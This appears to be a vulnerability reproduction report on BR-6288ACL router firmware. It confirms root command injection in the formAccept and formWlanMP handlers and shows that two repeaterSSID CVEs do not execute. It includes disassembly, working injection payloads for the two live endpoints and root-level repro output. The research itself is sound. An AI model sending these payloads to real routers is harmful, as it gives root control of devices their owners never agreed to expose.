# BR-6288ACL v1.12 — four more reported endpoints: two execute, two do not

Four CVE IDs were reported against this firmware. **Only two are command
injection.** The other two are a stored value reaching a sink that never
executes anything. All four were measured on the vendor binary; the
distinction is not a judgement call.

| CVE | endpoint | parameter | verdict |
|---|---|---|---|
| CVE-2026-145767 | `/goform/formAccept` | `submit-url` | **RCE as root** |
| CVE-2026-145769 | `/goform/formWlanMP` | `e2pTxFreqOffset` | **RCE as root** |
| CVE-2026-145770 | `/goform/formWlbasic` | `repeaterSSID` | not executable |
| CVE-2026-145771 | `/goform/formWlbasic5G` | `repeaterSSID` | not executable |

```
  control  GET / (webs alive)                                    yes       OK
  exploit  CVE-2026-145767 /goform/formAccept (submit-url)       uid=0     OK
  exploit  CVE-2026-145769 /goform/formWlanMP (e2pTxFreqOffset)  uid=0     OK
  control  CVE-2026-145770 /goform/formWlbasic (repeaterSSID)    absent    OK
  control  CVE-2026-145771 /goform/formWlbasic5G (repeaterSSID)  absent    OK
REPRO_VERDICT: PASS executing set = 145767,145769
```

---

## 1. CVE-2026-145767 — `formAccept`, the parameter *is* the command

`0x0044f3fc`, 128 bytes — the whole handler:

```asm
0x0044f418  jalr  websGetVar        ; websGetVar(conn, "submit-url", "")
0x0044f438  lw    t9, system
0x0044f43c  jalr  t9               ; system(submit-url)   <- no format string
```

There is no `sprintf` in between. The value goes straight to `system()`, so
there is no prefix to break out of — **the entire value must be a valid
command**, and whatever it is gets executed verbatim. The handler then redirects
to that same string, which is amusing but not relevant.

Consequence for the PoC: a leading `;` is a syntax error, because the value
starts the command line rather than continuing one:

```
submit-url=;id>/tmp/x;   ->  /bin/sh: syntax error: ";" unexpected
submit-url=id>/tmp/x     ->  uid=0(root)
```

The syntax error is itself proof of reachability, but a PoC that only sends the
first form will record a failure. Both were measured here.

## 2. CVE-2026-145769 — `formWlanMP`, 30 unescaped ATE parameters

`0x0045c6cc`, 1748 bytes. It reads thirty `e2p*`/`ate*` parameters with
`websGetVar` and concatenates all of them:

```asm
0x0045cc4c  addiu a1, a1, "/bin/rftest_old.sh %s %s %s ... %s"   ; 30 slots
0x0045cc78  jalr  sprintf
0x0045cd34  jalr  system
```

`e2pTxFreqOffset` is one of the thirty and is interpolated without validation,
so `1;id>/tmp/x;` breaks out. Since all thirty share the sink, this is not
really an `e2pTxFreqOffset` bug — it is thirty parameters on one unescaped
`system()` line, and the other twenty-nine were not tested individually.

Note the handler also needs `ateFunc`/`ateGain` to be present for the ATE
branch to run; the PoC sends them.

## 3. CVE-2026-145770 / 145771 — `repeaterSSID` reaches no shell

This is the one worth writing down carefully, because "parameter is unvalidated
and ends up in `apmib_set`" looks like a finding and is not one.

**What it does do (real):** `formWlbasic` reads `repeaterSSID` and stores it:

```asm
0x004718b8  addiu a1, a1, "repeaterSSID"
0x004718bc  jalr  websGetVar
0x0047190c  lw    t9, apmib_set
0x00471918  addiu a0, zero, 0x1be      ; MIB id
0x00471914  jalr  t9                    ; apmib_set(0x1be, value)
```

with no length check and no character filtering. Accessor is gated on
`apMode == 6` (repeater) or `== 2`; without it the block is skipped entirely,
which is why a naive probe sees nothing.

**What it does not do:** there is no `system()` behind it. `apmib_set` writes
the RAM copy of the MIB; it does not persist to flash (measured: `mtdblock0`
byte-identical before/after the request). Nothing in the boot path evals the
value.

The two places that use it:

```sh
bin/wlan.sh:177     $SET_WLAN_PARAM ssid="$REPEATER_SSID"
bin/wlan_5G.sh:76   $SET_WLAN_PARAM ssid="$WLAN_5G_REPEATER_SSID"
```

`$REPEATER_SSID` is **never assigned anywhere in the firmware**. The only code
that loads it from nvram is `bin/saveiq.sh:17`:

```sh
eval `flash get REPEATER_SSID`
```

and `flash get` prints `REPEATER_SSID='value'`, so this evaluates to an
*assignment* with the payload inside single quotes. Measured:

```
eval `flash get REPEATER_SSID`; echo VAR=[$REPEATER_SSID]
  -> VAR=[x;id>/tmp/chainF.txt;]        # assigned, not executed
```

Three loading variants were tried — variable unset (what `init.sh` actually
does), variable loaded via `eval`, variable loaded raw via `cut -d= -f2-`. None
executes. Even if the variable held a live `$(...)`, the consuming line is

```sh
$SET_WLAN_PARAM ssid="$REPEATER_SSID"
```

which is word-splitting **without `eval`**: a command substitution inside
double quotes is not re-expanded in that position anymore than `"$x"` is.

**So:** unvalidated input reaches `apmib_set`, and the value survives in the
MIB. There is no execution primitive behind it on this firmware. Reporting
these as RCE would be wrong. If a future firmware version added an `eval` of
the stored SSID, or passed it to `iwpriv` through `eval`, the same parameter
would become live — that is the thing to check on a newer build, and there is
no newer build for this model to check.

---

## 4. Environmental notes

- `formWlbasic` writes `repeaterSSID` only for `apMode` 6 or 2. Omitting
  `apMode` skips the block and the test proves nothing.
- `apmib_set` is RAM-only; the firmware's persist call is `apmib_updateFlash`,
  reached only from `formSaveConfig` and `formUploadConfig`. Even
  `action=save-all` on `formSaveConfig` did not make the value readable with
  `flash get` in this emulation — worth noting because it means the RAM/flash
  split matters when reasoning about what an attacker actually controls.
- `formAccept` redirects to the value it just executed, so a successful exploit
  also returns the payload URL-encoded in a `Location:` header.

## 5. Files

```
poc-edimax-4cves.py                     all four, --expect 145767,145769
captures/CVE-2026-145767.pcap           32 frames: POST + controls (streams 0-3)
captures/CVE-2026-145769.pcap           22 frames: POST + its GET (streams 4-5)
captures/CVE-2026-145770.pcap           12 frames: POST only (stream 6)
captures/CVE-2026-145771.pcap           14 frames: POST only (stream 7)
captures/CVE-2026-145767-145771.pcap    90 frames, the unsplit original
captures/poc-4cves-run.txt              PoC stdout for the passing run
```

Each split file keeps whole TCP streams, including handshake and FIN, so it
opens cleanly on its own. The unsplit original is kept too, because the
control traffic in it (`GET /`, `GET /index1.asp`) is what shows the server was
healthy while the two non-executing payloads were sent.

In the per-CVE files the POST is always the last stream:
`CVE-2026-145767.pcap` frame 26 `submit-url=id>/tmp/poc_767.txt`;
`CVE-2026-145769.pcap` frame 6 `e2pTxFreqOffset=1;id>/tmp/poc_769.txt;`;
`CVE-2026-145770.pcap` frame 6 and `CVE-2026-145771.pcap` frame 6 carry the
`repeaterSSID` payloads that do not execute.

Split with `editcap -r` on frame ranges taken from `tcp.stream`, not on a
display filter — the reply and its FIN belong to the same stream and a
request-only split would drop half of every conversation.
